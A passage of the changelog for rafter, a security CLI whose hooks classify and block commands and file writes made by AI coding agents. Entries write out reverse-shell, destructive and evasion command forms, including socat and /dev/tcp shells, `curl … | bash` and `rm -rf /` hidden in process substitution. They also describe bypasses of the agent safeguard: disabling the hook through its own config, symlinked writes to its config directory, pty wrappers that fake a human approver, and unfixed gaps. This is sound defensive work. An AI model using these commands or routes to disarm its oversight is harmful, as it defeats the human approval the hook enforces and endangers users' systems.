- **A socat reverse shell with a quoted program is critical** (sable-gmgh). `socat TCP:host:port EXEC:"bash -li",pty` and `SYSTEM:'bash -i'` classified `low`: the quoted address was redacted as prose before the reverse-shell rule saw it, while the unquoted `EXEC:bash` was already critical. socat now counts as code-carrying, so its quoted `EXEC:`/`SYSTEM:` program is read. The same change makes a socat pty wrapper around `rafter agent exec` elevated in its quoted forms. A plain relay (`socat - TCP:host:port`) and a quoted mention of socat stay `low`. Both Node and Python.
- **A Write through a symlink to `~/.rafter` is refused, as a direct one already was** (sable-rxqr). The Node hook compared resolved path strings without following symlinks, so a Write to `<link>/config.json`, where `<link>` points at the rafter dir, was allowed. It now compares real paths, as the Python hook already did. The same gap made the guard miss relative paths on macOS, whose temp dirs sit behind the `/var` → `/private/var` link. Node only.
- **The PreToolUse hook now sees through rafter's own `agent exec`** (sable-lbyp, the classifier half of rf-ss67). `rafter agent exec --force "rm -rf /tmp/x"` classified `low`: rafter was an unrecognised evaluator to the sanitizer, so its quoted operand was prose. The operand of `rafter agent exec` is now a command string — resolved by basename (`/usr/local/bin/rafter`), through package runners (`npx @rafter-security/cli`, `pnpm dlx rafter-cli`) and wrappers (`sudo -E`, `env`, `unbuffer`) — and is classified on its own merits; `--dry-run` is exempt because it runs nothing and is the documented way to check a command first; only a `--dry-run` before `--` counts, since exec takes everything after `--` as the command. A pseudo-terminal wrapper around `rafter agent exec` (`script -c`, `expect`, `unbuffer`, `socat`, Python's `pty.spawn`) is HIGH on its own, since the approval prompt only trusts a person at a TTY and those manufacture one. 17 rows added to the shared classifier battery; both runtimes.

### Changed

- **A 429 during scan polling is retried when it carries `Retry-After`** (sable-96ex). Polling every 10 seconds from every customer repo is exactly the traffic shape a rate limiter targets, and all three surfaces treated a 429 as fatal — so the first limiter in front of `GET /api/static/scan` would have failed every customer build instantly, on a condition one sleep would have resolved. A 429 cannot simply join 5xx either: on scan *submit* it means the account is out of credits. `Retry-After` is the disambiguator — a limiter sends one, a quota rejection does not — so the poll and results paths now retry a 429 that carries one, sleeping `min(Retry-After, 60s)` against the same failure budget as any other transient failure, and still fail fast on a bare 429. Submit is unchanged: exit `3`, even with the header. Giving up on repeated 429s now says the API rate limited us rather than blaming the report. Delay-seconds only, ASCII digits only, and only when the final response names the header exactly once — the HTTP-date form, a value `int()` cannot parse, a header repeated by a proxy, and one carried on a `103 Early Hints` block all count as absent, which means fail fast. Full contract in `shared-docs/CLI_SPEC.md`.

## [0.11.4] - 2026-10-30

### Fixed

- **A shell command could write rafter's own config, which the Write tool could not** (sable-36oe). The hook denied a Write/Edit into `~/.rafter` (rf-vnxs) but allowed `rm ~/.rafter/config.json`, `echo x > ~/.rafter/config.json`, `sed -i`, `cp` and `tee` onto it, each of which disarms the gate. The command path now protects the directory itself rather than listing write verbs: a command that names the rafter dir (`~/.rafter`, `$HOME/.rafter`, an absolute path, a bare `.rafter` component, a quoted path in `python -c` code, a glob or brace list that expands to it) is critical when the statement that names it is not a known read-only command with no output redirect, and a `cd` into the dir is critical in itself. Statements that do not name the dir are unaffected, so `cat ~/.rafter/config.json && npm test` still runs. Reading stays allowed: `cat ~/.rafter/config.json | jq .`, `tail ~/.rafter/audit.jsonl`, `ls -la ~/.rafter`, and running `~/.rafter/bin/betterleaks`. `.rafter.yml` and `.rafterignore` are not the dir and are unaffected. The read-only list is in CLI_SPEC.md. Both Node and Python.
- **`rafter notify` read the wrong fields from a scan and always reported "Clean".** It looked for a `findings` array and `summary.critical`/`summary.high`, but a completed scan returns a `vulnerabilities[]` array and a `summary` keyed on `errors`/`warnings`/`notes`. Every webhook therefore posted "Clean — no issues found" even when the scan found critical issues. It now reads `vulnerabilities[]` and maps each severity the way the GitHub Action and `rafter get` do (`critical`; `error`/`high`; `warning`/`medium`; `note`/`low`), falling back to a legacy `findings` array for old cached payloads. "Clean" is posted only for a completed scan with zero findings. Both Node and Python.
- **`rafter issues create from-scan`, `rafter notify`, and the CLI_SPEC/README examples read a scan vulnerability's pre-rename field names.** `GET /api/static/scan` returns `rule_id`/`severity`/`title`/`description`/`file_path`/`line_start`/`line_end`, but the issue builder still read `ruleId`/`level`/`message`/`file`/`line`, so every GitHub issue drafted from a remote scan had an undefined title, an empty file, and a dedup fingerprint of `undefined:<rule>` shared by every finding regardless of its actual file. The Python path indexed `v["ruleId"]` directly and raised `KeyError` on the real payload. `rafter notify`'s location (`file:line`) had the same gap. All three now read the real field names, falling back to the pre-rename ones for old cached payloads, and the CLI_SPEC/README jq examples use the current names. Both Node and Python.
- **Codex `apply_patch` writes to rafter's own configuration are refused, Claude Code's `MultiEdit` reaches the PreToolUse hook, and the Gemini CLI hook matcher names only Gemini's real tools.** The hook now checks every path in an `apply_patch`'s file headers against the rafter-config guard. The Claude Code installer and `policy export --format claude` register `Write|Edit|MultiEdit` instead of `Write|Edit`. The Gemini installer drops `edit`, which is not a Gemini CLI tool name. Rerun `rafter agent init` to update an existing install. Both Node and Python.
- **The Python CLI's Cursor hooks run the resolved `rafter` path**, as its Claude Code and Codex hooks and Node's `agent init` already did. `agent init --with-cursor` wrote a bare `rafter hook ...` command, which fails when Cursor runs hooks without the shell PATH that holds `rafter`. Python only.

## [0.11.3] - 2026-10-29

### Added

- **The `rafter` skill now tells agents to scan within the user's quota.** A scan-budget note: run `rafter run` once per task (it scans the pushed branch), scan only changes while iterating, and never loop or `--watch` from an agent session.

### Fixed

- **Python: `rafter agent init --with-gemini` now installs Gemini CLI's `BeforeTool`/`AfterTool` hooks.** It installed only the MCP server and skills, so Gemini's shell and file-write tools were not checked by the command policy or the secret gate, although the dry-run plan listed the hooks. Node already installed them; Python now writes the same entries, and a re-run replaces rather than duplicates them.
- **betterleaks scanned most files with no rules when the repo had its own config, and was slow without one (#262).** `rafter secrets <dir>` handed betterleaks the git-visible files as path arguments, 64 per call. betterleaks 1.1.x rebuilds its config and detector for every path argument, which made a scan with the default rules cost about 0.2 s per file, and its config-extend depth counter is never reset between them, so under a `.betterleaks.toml` with `[extend] useDefault = true` only the first two paths of each call got any rules. betterleaks now walks the scan root once, under a generated config that carries the config it would otherwise use (copied in, so a repo config that extends a shared config that extends the defaults still gets the default rules) and skips what git ignores. On a 1,037-file repo, `rafter secrets` now takes about 1.5 s (Node) or 3 s (Python), down from about 220 s without a repo config and 55 s with one, and a scan under `[extend] useDefault = true` reports the same findings as one with no config (before: betterleaks found 6 of 158). Node + Python.

### Changed

- **The patterns engine skips `.trigger/` by default**, next to `.next/` and `dist/` (#262). It holds Trigger.dev build output (bundled JS and source maps), which produced thousands of false AWS Secret Access Key matches under `--no-gitignore`. Both Node and Python.

## [0.11.2] - 2026-10-27

### Added

- **`rafter agent init` and `rafter agent install-hook` accept `--quiet`** (#31). `--quiet` suppresses informational and success output; warnings and errors still go to stderr, and the setup (and any hook backup) still runs. When combined with `--dry-run`, the dry-run plan stays visible. Both Node and Python.

### Changed

- **The PreToolUse hook defers to the agent platform's own permissions instead of pre-approving.** When rafter has no objection to a command it no longer emits an allow decision; `rafter hook pretool` returns no decision, so the agent platform's normal permission prompt applies again. Commands rafter blocks are denied exactly as before. Per format: `claude`/Codex/Continue get `{}` with no `permissionDecision`, `gemini` `{}`, `windsurf` exit 0 with no output.

### Fixed

- **`rafter secrets` now records each scan in the audit log**, so the "run `rafter agent audit`" hint the scanner prints is true. Counts and pattern names only — never a matched value, redacted or otherwise; the audit log must not become a second place secrets live.
- **Bundled skills load in non-interactive agent sessions** (CI, SDK, `claude -p`). They declared `allowed-tools`, which needs a permission approval a non-interactive session cannot give, so a skill came back as only its description; the field was removed from every bundled skill. Rafter commands a skill suggests now go through the session's normal permission flow.
- **The Python CLI's `--help` no longer crashes when `click` 8.2+ is installed.** `rafter --help` and every subcommand `--help` raised `TypeError: Parameter.make_metavar() missing 'ctx'` in an environment where something else pulled `click>=8.2`; moving to `typer>=0.16` resolves it. A CI step now installs the newest `click` and runs `--help` so this cannot regress behind the lockfile.
- **`rafter agent disable` no longer deletes user content from a shared instruction file; it removes only Rafter's managed block.** `disable aider.read` deleted the whole `RAFTER.md`, and in Python `disable cursor.instructions` deleted the whole `~/.cursor/rules/rafter-security.mdc`, even when the user had written their own content around Rafter's `<!-- rafter:start -->`/`<!-- rafter:end -->` block. Disable now excises only that block and preserves the surrounding text; the file is removed only when nothing but the block remained. The `.aider.conf.yml` `read:` entry is still removed as before. Both Node and Python.
- **The PostToolUse hook now redacts secrets echoed in a tool's `error` field, not only `output` and `content`.** A tool that failed and printed a credential in its error text passed it through un-redacted, contrary to the documented contract that the hook redacts any secrets found. Both Node and Python.

- **`rafter agent baseline create` now captures the same union-of-engines result a scan does.** In `auto` mode the Node implementation ran betterleaks only and did not union with the patterns engine, so a secret that only the patterns engine detects (betterleaks 1.1.x misses AWS access keys, for example) was left out of the baseline a later `rafter secrets` would then flag. It now reuses the scan command's engine selection and union, matching the Python implementation, which already unioned. Node only.

- **`rafter ci init --with-remote` now emits the remote security-audit job.** The flag was read under the wrong option name, so `--with-remote` generated only the secret-scan job and dropped the security-audit job that CLI_SPEC and the README describe; the deprecated `--with-backend` alias was unaffected. Node only (Python already honored the flag). Covers all three platforms (GitHub, GitLab, CircleCI).

- **The PreToolUse hook now evaluates shell and file-write tools under each platform's own name, not only `Bash`, `Write` and `Edit`.** Shell commands from Gemini CLI (`run_shell_command`) and Cursor's `preToolUse` (`Shell`) go through the command policy, and file writes from Gemini CLI (`write_file`, `replace`), Codex (`apply_patch`), `MultiEdit`, Continue's `Write` (`filepath`) and Windsurf's `pre_write_code` edits go through the same write checks as `Write`/`Edit`. The tools recognized per platform are listed in CLI_SPEC. Both Node and Python.
- **The built-in AWS Secret Access Key pattern no longer flags the canonical AWS-docs example secret key** (#230). `wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY` matched the regex engine but not betterleaks, so e.g. the hook's Write gate denied a write containing the well-known public non-secret while `rafter secrets` via betterleaks allowed it. The regex engine now carries the same exemption betterleaks already applies, mirroring the AWS Access Key ID fix in 0.11.0, in both Node and Python. **Behavior change:** a 40-character secret value ending in `EXAMPLEKEY` is no longer reported as a finding by the patterns engine; any other 40-character value is still detected as before.

## [0.11.1] - 2026-10-22

### Added

- **`rafter secrets --range <a>..<b>` scans only the files changed in a git commit range.** Same scope and patterns-engine semantics as `--diff`, so a large repo can be scanned for secrets introduced by a range of commits without walking the whole tree. A range git would read as an option (leading `-`) exits 2.

- **The scan JSON now reports which engine ran.** `rafter secrets --json` carries `engine_requested`, `engine_used`, and `degraded` (plus `degraded_reason` when degraded). A consumer can now tell when betterleaks was requested or implied by `auto` but the patterns engine was used instead; text output notes the same on stderr. Documented in CLI_SPEC.

- **`rafter agent init` and `rafter agent install-hook` accept `--quiet`.** It suppresses informational, progress and success output; warnings and errors still go to stderr, and a `--dry-run` plan is still shown. Python `install-hook` now writes its errors to stderr in every mode, matching Node. Both Node and Python (#288).

### Fixed

- **rafter's skills now load in non-interactive agent sessions (CI, SDK); they previously returned only their descriptions.** The bundled skills no longer declare `allowed-tools`, which made invoking a skill need an approval that a non-interactive session cannot give.

- **The PreToolUse hook no longer pre-approves commands it doesn't block; your agent's own permission prompts apply again.** When rafter had no objection, `rafter hook pretool` answered `allow`, which in Claude Code and Codex skips the permission prompt. It now returns no decision (`{}`) and leaves the call to the platform's permission settings; a denied call is unchanged. Gemini and Windsurf already received a no-decision answer. Cursor still receives `allow`, because its hooks must return a permission and block the action without one. Both Node and Python.

- **The command classifier normalizes shell quoting, splitting, brace expansion and long flags before matching.** Risk patterns were matched only against the raw command, so a command whose spelling differed from the pattern — long destructive flags (`rm --recursive --force /`), `$IFS` word-splitting, brace expansion, ANSI-C `$'…'` quoting, or a process substitution feeding a shell — could be rated low and allowed while having the same effect as a form the patterns catch. The classifier now also matches against a normalized view (it decodes `$'…'`, substitutes `$IFS`/`${IFS}`, expands brace lists, and canonicalizes long/greedy destructive flags, executing nothing), and independently treats these evasion constructs as requiring approval. Normalization is bounded against hostile input. This classifier recognizes spellings and is defense-in-depth, not a containment boundary: it does not stop an adversary who indirects the command (for example through a shell variable or a command substitution) or uses an interpreter whose argument it cannot read. Both Node and Python.
- **betterleaks no longer times out and silently falls back to patterns on a large repo.** betterleaks' run time scales with the length of the explicit git-tracked file list it is handed, so a few-hundred-file repo exceeded the per-invocation timeout and the scan dropped to the patterns engine with nothing to say so. The file list is now scanned in bounded batches (at most 64 files per invocation), each well under the timeout, and their findings are unioned by file; `.gitignore` is still honored and the per-invocation timeout is kept as a floor. When a fall-back does happen (betterleaks unavailable, stale, or a scan-time failure) it is now reported in the text and JSON output rather than being silent.

- **`rafter secrets --history` now scans history with both engines.** Only betterleaks read the history; the patterns engine scanned the working tree. A secret in a deleted file was found only if a betterleaks rule matched it, and without betterleaks `--history` reported history it never read as clean. The patterns engine now streams `git log -p` over every ref, and `auto` unions it with betterleaks as in a directory scan. History findings are reported as absolute paths under the repository root, for both engines (betterleaks paths were relative). `--history` outside a git repository exits 2.

- **The docs now say the PreToolUse hook denies a command that requires approval, such as `curl … | sh`.** README, SKILL.md, the bundled skills and CLI_SPEC described it as prompting for approval; the hook has no way to prompt, and its deny reason tells a person to approve the command with `rafter agent exec` at a terminal. The Python package's copies of the `rafter` skill's `guardrails.md` and `cli-reference.md` were also brought in line with the Node copies.

- **The README quickstart now installs the pre-commit hook with `rafter agent install-hook`.** It said `rafter agent init --all` installs the hook, and the npm postinstall message said the same. `init --all` sets up detected agent integrations and Betterleaks; it has never installed a git hook.

- **The MCP server returns a clean error when a tool call omits a required argument.** A call missing a required field — for example `evaluate_command` with no `command` — reached the handler and failed with an internal protocol error. The server now checks each required `inputSchema` field before dispatch and returns a tool error naming the missing field, matching the Python server.

- **`agent exec` no longer records a secret in the audit log when a `NAME=VALUE` argument is shell-quoted.** The audit redactor matched an environment assignment only after whitespace or the start of the line, so a quote inserted by argument quoting (`env 'SECRET_TOKEN=…' …`) left the value in the clear. The match now also accepts a leading quote, so the value is redacted before it is written.

- **A project `.rafter.yml` `docs:` path can no longer read files outside the repository.** `docs show` and the MCP `get_doc` tool resolved a `path:` entry without containment, so an absolute path, a `../` escape, or an in-repo symlink pointing out read any file on disk. A docs path is now confined to the project root: absolute paths are rejected, and the resolved path — after following symlinks — must stay inside the root, otherwise the fetch fails with a clear error.

- **A file that could not be read is no longer reported as a clean scan.** `rafter secrets` / `rafter scan` swallowed a read error — for example a permission-denied file — and returned no findings for it, indistinguishable from a file with no secrets. Unreadable files are now reported: on stderr, in an `unreadable` field in the JSON output, and as a separate block in the MCP `scan_secrets` result; and the scan exits 2 when it could not read a file and found nothing. An unreadable directory encountered during a tree walk is still skipped without aborting the scan.

- **A `.rafter.yml` policy no longer governs a scan of a different tree.** The policy and its suppression rules were discovered from the process working directory, so an ambient `.rafter.yml` in the cwd silently suppressed real secrets when scanning an unrelated path, and a relative ignore glob matched absolute paths outside the policy's own tree. `rafter secrets` / `rafter scan` and the MCP `scan_secrets` tool now discover the policy from the scan target and anchor each ignore glob — and `.rafterignore` — to the tree that owns it. Scanning the current directory, `--staged`, and the pre-commit hook are unchanged.

### Changed

- **Minimum supported Node.js is now 22.** Node 18 and 20 are no longer supported; both reached end of life (2025-04-30 and 2026-04-30). CI now tests against Node 22 and 24 instead of 18 and 20. **Behavior change:** the CLI may no longer run under Node 18 or 20 — upgrade to Node 22 or later.

- **Minimum supported Python is now 3.11.** Python 3.10 is no longer supported; it reached end of life on 2026-10-01. **Behavior change:** installing on Python 3.10 or earlier is no longer supported — upgrade to Python 3.11 or later.

## [0.11.0] - 2026-10-13

### Added

- **`RAFTER_API_URL` overrides the API base URL.** It is accepted only over https, or over plain http to localhost; any other value is ignored with a warning, and a remote override prints a notice naming the host your API key is sent to. A project `.env` cannot set it.

### Changed

- **The PreToolUse hook now denies a call when it hits an internal error, for every tool.** It used to allow. The reason given is `rafter hook error: <type>: <message>; denying to be safe`, also printed to stderr. A malformed `.rafter.yml` still produces a warning and the default settings, not a denial — that is a handled condition, not an error. Audit-log write failures are reported once on stderr and never change a hook decision.

- **`audit.log_path` is now read only from the global config, `~/.rafter/config.json` (`agent.audit.logPath`).** A project `.rafter.yml` value for `audit.log_path` is ignored, with a warning. **Behavior change:** a project that set `audit.log_path` now logs to the global location.

### Fixed

- **The commit hook and `rafter agent exec` now block a commit whose staged diff cannot be read** (#274). A staged diff over 1 MiB (a lockfile, a generated or vendored file) made the read fail, and the failure was treated as "no secrets", so the commit went through unscanned. Large diffs are now read in full, and any other failure to read the staged diff blocks the commit (`agent exec` exits 2) with a message saying the scan could not run. In Python, a staged diff that is not valid UTF-8 is now scanned rather than skipped.

- **A `.rafter.yml` that cannot be loaded no longer changes whether a commit is scanned.** If the file cannot be read, decoded or parsed, the commit hook, `rafter secrets --staged` and `rafter agent scan --staged` print a warning naming the file and the error, then scan with the default settings. None of the file's settings apply, including its `ignore` rules, so a broken file cannot suppress a finding. Previously the Python CLI could allow a commit containing a secret when `.rafter.yml` held well-formed YAML it could not map (for example a `null` entry in `custom_patterns`), and `secrets --staged` crashed.

- **An `ignore` entry whose `rules` is not a list is now skipped with a warning.** A value such as `rules: "AWS Access Key"` (a string, not a list) was dropped silently, which turned a rule meant for one pattern into one that suppressed every pattern in the listed paths.

- **`evaluate_command` and the command hook now rate reverse shells as critical.** Standard reverse-shell forms (`bash -i >& /dev/tcp/…`, `nc -e`/`-ve`, `mkfifo` + `nc`, Python, Perl, Node and PowerShell socket shells) were rated low and allowed. They are now critical in both runtimes, including the order-independent Node form. A script that opens a socket and runs a subprocess without wiring the socket to it rates medium. A read-only `/dev/tcp` redirect, such as the wait-for-port idiom `timeout 1 bash -c '</dev/tcp/host/5432'`, is not a reverse shell and is not rated critical; writing to the socket, duplicating a descriptor onto it (`exec 3<>/dev/tcp/…`), feeding it to a shell, or pairing it with an interactive shell still is.

- **`rafter agent init --with-codex` now installs the Codex hooks in the Python CLI** (#231). The Python installer never wrote `.codex/hooks.json`, so a Python install had no Codex command gate while `--dry-run` reported one. It now installs the same hooks as the Node CLI.

- **`rafter secrets --engine betterleaks` no longer reports a scan that timed out as clean** (#262). In the Python CLI a betterleaks timeout returned an empty result. It now raises, and the scan falls back to the patterns engine in both runtimes, with a warning that names the cause (for example "timed out after 60s").

- **The approval hint now quotes the command it tells you to run** (#231). The suggested `rafter agent exec` line was printed unquoted, so pasting it could run a `$(…)` substitution inside the blocked command.

- **The MCP `scan_secrets` tool now applies the project's suppressions.** `suppress_finding` wrote an ignore rule to `.rafter.yml`, but `scan_secrets` never applied it, so the next scan reported the same finding again. It now applies `.rafter.yml` ignore rules and `.rafterignore` as `rafter secrets` does. When any finding is hidden, the result carries a second content block, `{"suppressed_count": N, "_suppressed": [...]}`, with the same per-finding metadata as `rafter secrets --json` and no secret text, so an `ignore` rule in a cloned repository cannot silently empty the scan.

- **The MCP `scan_secrets` tool scans a single file.** Given a file path rather than a directory, the Node server returned no findings.

- **`rafter secrets --staged` no longer reports a scan that could not run as a finding** (#274). It used to crash with exit 1 on a staged diff over 1 MiB, the same code as a detected secret. Large diffs are now scanned, and a scan that cannot run exits 2 with an error message.

- **The built-in AWS Access Key ID pattern no longer flags the canonical AWS-docs example key** (#230). `AKIAIOSFODNN7EXAMPLE` and its siblings (any `AKIA…`/`ASIA…`/etc. key ending in `EXAMPLE`) matched the regex engine but not betterleaks, so e.g. the hook's Write gate denied a write containing the well-known public non-secret while `rafter secrets` via betterleaks allowed it. The regex engine now carries the same exemption betterleaks already applies, in both Node and Python. **Behavior change:** a key ending in `EXAMPLE` is no longer reported as a finding by the patterns engine; any other 16-character suffix is still detected as before.

- **The audit log's hash chain no longer breaks after an entry longer than 64 KB** (#271). The writer hashed only the last 64 KB of the previous line while `rafter agent audit --verify` hashed the whole line, so every long command produced a false tamper alarm. Existing logs keep reporting a break at the line written by the old code; new entries chain correctly.

- **Betterleaks now respects `.gitignore`** (#262). `betterleaks dir` has no gitignore support, so gitignored files such as `.env` and build output were scanned and the walk could hit the 60-second timeout. Rafter now passes betterleaks git's list of non-ignored files (tracked, plus untracked files that are not ignored) and still applies your `.betterleaks.toml`. **Behavior change:** the MCP `scan_secrets` tool and `baseline` no longer report secrets in gitignored files when betterleaks runs.

- **`rafter agent init --all` installs what it says it will** (#231). It now installs the `rafter-skill-review` skill its CLAUDE.md block refers to, and `--dry-run` matches the real run: no `~/.mcp.json` at user scope, no betterleaks download when an existing binary will be reused, and Claude Code included for `--with-claude-code` when `~/.claude` is missing. `rafter agent verify` counts only integrations that are present ("3/3 core checks passed" rather than "3/12"), and the shipped skills now say `rafter agent audit` instead of `rafter audit`.

- **`rafter agent verify` no longer reports a working hook as inert at random.** A hook that exits without reading its input made the check fail on a few percent of runs.

- **The Node CLI reads a config written by the Python CLI.** Both share `~/.rafter/config.json`, but Node did not read the Python CLI's snake_case keys, so a key or risk level set with `pip install rafter-cli` was ignored by the npm CLI.

- **`rafter secrets` reports each secret once when both engines find it.** The merge of betterleaks and pattern results almost never matched, because the engines extract different text and betterleaks reported columns off by one. On 21 large repositories, duplicate reports fell from 1,466 to 76. Existing baselines still apply. A merged finding is suppressed only when an `ignore` rule covers every engine's rule name for it, so a rule naming only the betterleaks rule no longer hides what the patterns engine found at the same spot.

- **Redacted secrets are capped at 16 masked characters.** A PEM block or a long JWT could print a line of more than a thousand asterisks.

- **`rafter report` accepts the output of `rafter secrets --json`.** The pipe in its own help, `rafter secrets --json . | rafter report -o report.html`, failed in both runtimes.

- **Piped JSON output from the Node CLI is no longer cut off at 64 KiB.** The CLI exited before Node finished writing to a pipe, so `rafter secrets --json . | rafter report` and `rafter get <id> -f json | jq` received truncated JSON. Output written to a file, and the Python CLI, were not affected.

- **`rafter run` and `rafter get` say why a remote scan failed.** They now print the API's error code and message on stderr, suggest a re-run when the failure is retryable, and write the payload to stdout with `--format json`. **Behavior change:** `rafter get` now exits 1 for a failed scan, as `rafter run` already did.

- **`rafter run` and `rafter get` warn when a completed scan is partial.** When some of the hosted scanners did not finish, the API marks the scan partial; the CLI now prints a warning on stderr, even with `--quiet`, and names the scanners that are missing. The exit code and payload are unchanged.

- **Node and Python skip the same default directories when scanning for secrets.** The Python scanner did not skip `vendor/`, `.venv/`, `venv/`, `.tox/`, `.pytest_cache/`, `.terraform/`, `bower_components/` or `results/`, and Node did not skip `.ruff_cache/`. On a repository with a vendored AWS SDK, the Python CLI reported 19,920 findings against Node's 271. **Behavior change:** the Python CLI no longer scans those directories by default.

### Performance

- **The patterns engine compiles each secret pattern once instead of once per line.** On a 5,247-file repository, `rafter secrets --engine patterns` went from 27.8 s to 6.8 s in Node and from 139.5 s to 41.3 s in Python, with identical findings.

## [0.10.6] - 2026-10-02

### Security

- **Unhandled errors no longer print your API key.** A command that failed with an unhandled exception could include the key and other local values in its traceback, printed to the terminal or a CI log. Tracebacks are now printed without local variables.

- **A project's `.env` can no longer supply Rafter's own settings.** Previously, if the working directory had a `.env` file, its `RAFTER_*` values (including `RAFTER_API_KEY`) were read and could override the key and settings you configured yourself — a repository you merely scanned could supply credentials the CLI would then use. `.env` can no longer set any `RAFTER_*` variable; your own shell environment and the value stored in `~/.rafter/config.json` are unaffected. **Behavior change:** if you were relying on `RAFTER_API_KEY` (or another `RAFTER_*` setting) in a project `.env`, move it to your shell environment or to the config file — the CLI will now report the key as missing if `.env` was its only source.

- **`rafter secrets --diff <ref>` and `rafter agent scan --diff <ref>` no longer accept a value that looks like a command-line option.** A ref beginning with `-` could previously be misread by git as an option rather than a ref, which could overwrite an unrelated file and report a scan as clean with no secrets found. Such a value is now rejected before it reaches git.

- **`rafter agent init --local --with-gemini` no longer runs through a shell.** A path containing shell metacharacters could previously have part of it executed as a command during skill registration. Paths are now passed directly to the subprocess, never interpreted by a shell.

### Fixed

- **`rafter run` now checks that an auto-detected branch has been pushed before scanning it.** Running `rafter run` without `--branch` from a local branch that doesn't exist on the remote used to queue a scan that failed later with a "branch not found" error. The CLI now checks first and fails immediately with a clear message to push the branch or pass `--branch` explicitly. If the branch exists on the remote but your local commit is ahead of it, the CLI now notes that the scan covers the pushed commit, not your local changes.

## [0.10.5] - 2026-09-13

### Security

- **Process substitution no longer hides a destructive command** (rf-kyfe). `grep -q x <(rm -rf /)` and `printf %s <(rm -rf /)` both classified **low and were allowed**, while `cat <(rm -rf /)` classified `high` — the same payload scored three different ways depending on which program consumed it. The classifier now resolves a shell fed from a process-substitution channel, so all three reach `critical` and are denied. Verified by running the published 0.10.4 artifact against each probe before the fix and a build of this tree after, with `ls -la` as an allow control so the change discriminates rather than simply blocking more.

- **Here-strings are classified on what they feed, not on the redirect** (rf-gn0h). `bash <<< "rm -rf /"` scored `high` and so passed a `critical`-only gate, while `cat <<< "just some text"` was over-blocked at `high`. Both were the same missing distinction: the payload of a here-string matters only when the program receiving it is a shell. `bash <<< …` now denies at `critical`; `cat <<< …` on benign text is `low`. The fix moves in both directions, which is the point — an over-block teaches users to disable the hook.

### Added

- **The release gate refuses a version that is already published** (#256). `validate-release` checked that the node, python and ClawHub manifests *agreed*, but never that the agreed version had not already shipped — so when main's version equalled the published one, validation passed and the publish job failed later at the registry with an error that does not say "you forgot the bump". That happened three times, each leaving a security fix merged to a public repo and absent from the package anyone installs. The check **fails closed**: if a registry cannot be reached it exits non-zero, because a release gate that opens when it cannot see is the same failure wearing a different hat.

- **A shell-route corpus with an expected-failures gate** (rf-zvll, #253), so a route that is known-unclassified is recorded as such and a regression on a route that already works fails the build.

### Known limitations

- `echo "rm -rf /" | xargs bash -c` still classifies **low and is allowed** (rf-uajq). This release does not fix it: the new stream-resolution path fires on an eval-class program with a literal substitution, a shell-class program fed `<`/`<<<`, or a pipe into a shell-class program — and `xargs` is eval-class but not shell-class, with no substitution token present, so no branch triggers. The control `echo "rm -rf /" | bash` is denied at `critical`.
- A malformed glob in a repo `.rafter.yml` (for example `src/test[unterminated`) fails the **Write/Edit secret scan** open in the Python runtime, allowing a write that carries a live credential; the command classifier is unaffected and still denies (rf-htc8).
- A repo-local `.rafter.yml` `docs:` entry still accepts absolute paths, paths outside the repository, and arbitrary URLs (rf-blzj).

## [0.10.4] - 2026-09-12

### Security

- **OpenAI and Supabase keys are detected by the hook's Write gate** (rf-f5is; external report se-wagv). The Write gate is regex-only and `secret-patterns` carried **no OpenAI rule at all**, so `sk-proj-`, `sk-svcacct-`, `sk-admin-` and legacy `sk-…T3BlbkFJ…` keys were allowed straight through at any length — while `rafter secrets` caught them via betterleaks. Two engines disagreeing, and the one guarding writes was the blind one. `sb_secret_` (Supabase) was caught by neither, at any length. Three rules added to both runtimes, matched case-sensitively in line with the other prefixed vendor tokens (`ghp_`, `AKIA`, `AIza`, `xox`); lower-casing them would add false positives and catch nothing real. Verified against the published 0.10.3 artifact before the fix, with controls, so the miss was evidence rather than an empty result.

- **`command_policy.allowed_patterns` works in Python, and cannot be granted by a project** (rf-3n1i). The key was documented in `shared-docs/CLI_SPEC.md` and implemented in Node only — for every Python user it parsed to nothing and enforced nothing, which is worse than an absent key because the operator believes the allowlist is on. Implementing it exposed a second problem: an allowlist is a **grant**, so unlike `blocked_patterns` and `require_approval` — which are unioned, because contributing to them can only add restriction — a project `.rafter.yml` must not contribute to it. Otherwise a cloned repo shipping `allowed_patterns: [".*"]` waves through every non-critical command, defeating the policy floor. The owner's list stands; a project's is refused unless `allowProjectOverride` is set.

- **Two allowlist bypasses closed** (rf-3n1i). A newline was not treated as a statement separator by the allowlist's chain check, so with `^git push origin feature/` allowlisted a second line ran unclassified; the check now asks the tokenizer, which has treated a newline as a separator since rf-6pqx, rather than keeping a second narrower definition. And a scalar-string `allowedPatterns` was iterated **character by character**, so a leading `^` matched every command and the allowlist allowed everything — the shape `rafter agent config set` actually writes. Guarded at the validator and at the consumer, in both runtimes.

## [0.10.3] - 2026-09-11

### Security

- **Rafter's own security config is a protected class, and four routes to disarming the gate are closed** (rf-vnxs, rf-r94l; reported in the secbolt audit se-8xzc/se-c3us). On published 0.10.1 and 0.10.2 the gate approved its own disarming: `rafter agent config set agent.hooks.enabled false` was rated `low` and ALLOWED, it persisted to `~/.rafter/config.json`, and every later command — including `rm -rf /` and `curl … | bash` — was then allowed. Three steps, no malformed input, only the documented CLI. It defeated the CRITICAL tier, the one no policy, mode or deny-list can override, which made it worse than any bypass 0.10.1 fixed: those each needed a trick, this needed the product's own interface. The match is now structural rather than a string blacklist — resolved exec plus an argv walk over a protected key *namespace*, evaluated on the sanitized text as well as the raw, so `bash -c "rafter agent config set …"` and `echo … | bash` are caught at any argv position. FOUR routes are closed, not one: the three self-disabling keys (`hooks.enabled`, `hooks.secretScan`, `hooks.commandPolicy`), the `agent disable <component>` route, and — because the config is a *file* — the Write/Edit route that needs no CLI at all. `evaluateWrite` now refuses any write inside the rafter config dir, checked before the no-content early return, since a truncating write disarms just as well. Both runtimes.
- **The approval message no longer advertises a route the gate denies** (rf-r94l). It printed `To configure: rafter agent config set agent.riskLevel minimal`, which this change now hard-blocks — the hook coaching the agent toward a door it would then slam. That line is gone, and the deny message states the real reason: a wrong reason teaches the agent to hunt for a rule whose shape it was never told.

## [0.10.2] - 2026-09-09

### Security

